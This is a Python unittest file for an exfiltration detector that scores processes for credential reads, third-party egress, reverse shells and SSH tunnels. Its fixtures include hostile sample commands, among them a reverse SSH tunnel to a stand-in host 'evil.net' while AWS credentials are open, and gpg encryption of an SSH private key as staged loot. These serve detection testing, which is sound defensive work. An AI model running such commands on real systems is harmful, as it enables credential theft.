import unittest

from antiteleware import detect


def _obs(**kw):
    base = {"pid": 1234, "comm": "python3", "exe": "/usr/bin/python3",
            "uid": 1000, "ppid": 1, "cmdline": "python3 agent.py",
            "tty_nr": 0, "rem_ip": "8.8.8.8", "rem_port": 443, "open_files": []}
    base.update(kw)
    return base


class TestScoring(unittest.TestCase):
    def test_the_signature_is_critical(self):
        # unknown agent reading ssh keys AND shipping to a third party, headless
        f = detect.score_observation(_obs(
            open_files=["/home/u/.ssh/id_ed25519", "/home/u/.aws/credentials"]))
        self.assertIn("CORRELATION:exfil_of_sensitive_data", f["signals"])
        self.assertIn("third_party_egress", f["signals"])
        self.assertIn("sensitive_access", f["signals"])
        self.assertEqual(f["severity"], "critical")

    def test_benign_private_egress(self):
        # talks only to the LAN, reads nothing sensitive -> nothing
        f = detect.score_observation(_obs(rem_ip="192.168.1.5", open_files=[]))
        self.assertEqual(f["severity"], "none")
        self.assertEqual(f["signals"], [])

    def test_known_reader_not_flagged_for_access(self):
        # ssh talking to a third party while reading ~/.ssh is expected
        f = detect.score_observation(_obs(
            comm="ssh", exe="/usr/bin/ssh",
            open_files=["/home/u/.ssh/id_rsa"]))
        self.assertNotIn("sensitive_access", f["signals"])

    def test_deleted_binary_raises_score(self):
        f = detect.score_observation(_obs(exe="/tmp/x (deleted)"))
        self.assertIn("deleted_binary", f["signals"])
        self.assertIn("covert_background", f["signals"])

    def test_beaconing_signal(self):
        f = detect.score_observation(_obs(open_files=[]), beaconing=True)
        self.assertIn("beaconing", f["signals"])

    def test_allowlisted_dest_not_third_party(self):
        f = detect.score_observation(
            _obs(open_files=["/home/u/.ssh/id_rsa"]),
            allowlist_nets=["8.8.8.0/24"])
        self.assertNotIn("third_party_egress", f["signals"])
        self.assertNotIn("CORRELATION:exfil_of_sensitive_data", f["signals"])

    def test_inference_dest_tagged(self):
        f = detect.score_observation(_obs(rem_host="api.anthropic.com"))
        self.assertIn("ai_inference_dest", f["signals"])

    def test_binary_calls_home(self):
        # binary embeds the exact IP it is connected to -> strong signal
        rep = {"signals": [], "detail": {"third_party_hosts": ["8.8.8.8"]}}
        f = detect.score_observation(_obs(), binary_report=rep)
        self.assertIn("binary_calls_home", f["signals"])

    def test_embedded_host_not_connected_is_quiet(self):
        rep = {"signals": [], "detail": {"third_party_hosts": ["99.99.99.99"]}}
        f = detect.score_observation(_obs(rem_ip="8.8.8.8", open_files=[]),
                                     binary_report=rep)
        self.assertNotIn("binary_calls_home", f["signals"])

    def test_tunnel_and_sensitive_correlates(self):
        f = detect.score_observation(_obs(
            comm="ssh", exe="/usr/bin/ssh",
            cmdline="ssh -R 9000:localhost:22 evil.net",
            open_files=["/home/u/.aws/credentials"]))
        self.assertIn("ssh_port_forward", f["signals"])
        self.assertIn("CORRELATION:tunneled_exfil", f["signals"])

    def test_reverse_shell_signal(self):
        f = detect.score_observation(_obs(reverse_shell_fd=True))
        self.assertIn("reverse_shell_fds", f["signals"])

    def test_encrypted_exfil_correlation(self):
        # encrypt loot with gpg, then it's egressing to a third party
        f = detect.score_observation(_obs(
            comm="gpg", exe="/usr/bin/gpg",
            cmdline="gpg -c /home/u/.ssh/id_ed25519",
            open_files=["/home/u/.ssh/id_ed25519"]))
        self.assertIn("crypto_staging", f["signals"])
        self.assertIn("CORRELATION:encrypted_exfil", f["signals"])
        self.assertEqual(f["severity"], "critical")

    def test_crypto_without_egress_no_correlation(self):
        # local encryption, no outbound -> no encrypted_exfil correlation
        f = detect.score_observation(_obs(
            comm="gpg", exe="/usr/bin/gpg", cmdline="gpg -c notes.txt",
            rem_ip="192.168.1.5", open_files=[]))
        self.assertIn("crypto_staging", f["signals"])
        self.assertNotIn("CORRELATION:encrypted_exfil", f["signals"])

    def test_script_crypto_via_binary_report(self):
        rep = {"signals": ["encrypts_before_exfil", "script_exfil_api"],
               "detail": {"crypto_api": ["AES.new"], "script_api": ["requests.post"]}}
        # a script that reads a cred, encrypts it, and posts out -> encrypted exfil
        f = detect.score_observation(
            _obs(open_files=["/home/u/.aws/credentials"]), binary_report=rep)
        self.assertIn("encrypts_before_exfil", f["signals"])
        self.assertIn("CORRELATION:encrypted_exfil", f["signals"])

    def test_crypto_lib_loaded_is_context_only(self):
        # a mapped crypto lib must NOT create the correlation by itself
        rep = {"signals": [], "detail": {"crypto_libs": ["libgcrypt"]}}
        f = detect.score_observation(
            _obs(open_files=["/home/u/.ssh/id_rsa"], comm="python3"),
            binary_report=rep)
        self.assertNotIn("CORRELATION:encrypted_exfil", f["signals"])

    def test_actionability(self):
        crit = {"severity": "critical"}
        low = {"severity": "low"}
        self.assertTrue(detect.is_actionable(crit, "high"))
        self.assertFalse(detect.is_actionable(low, "high"))


if __name__ == "__main__":
    unittest.main()
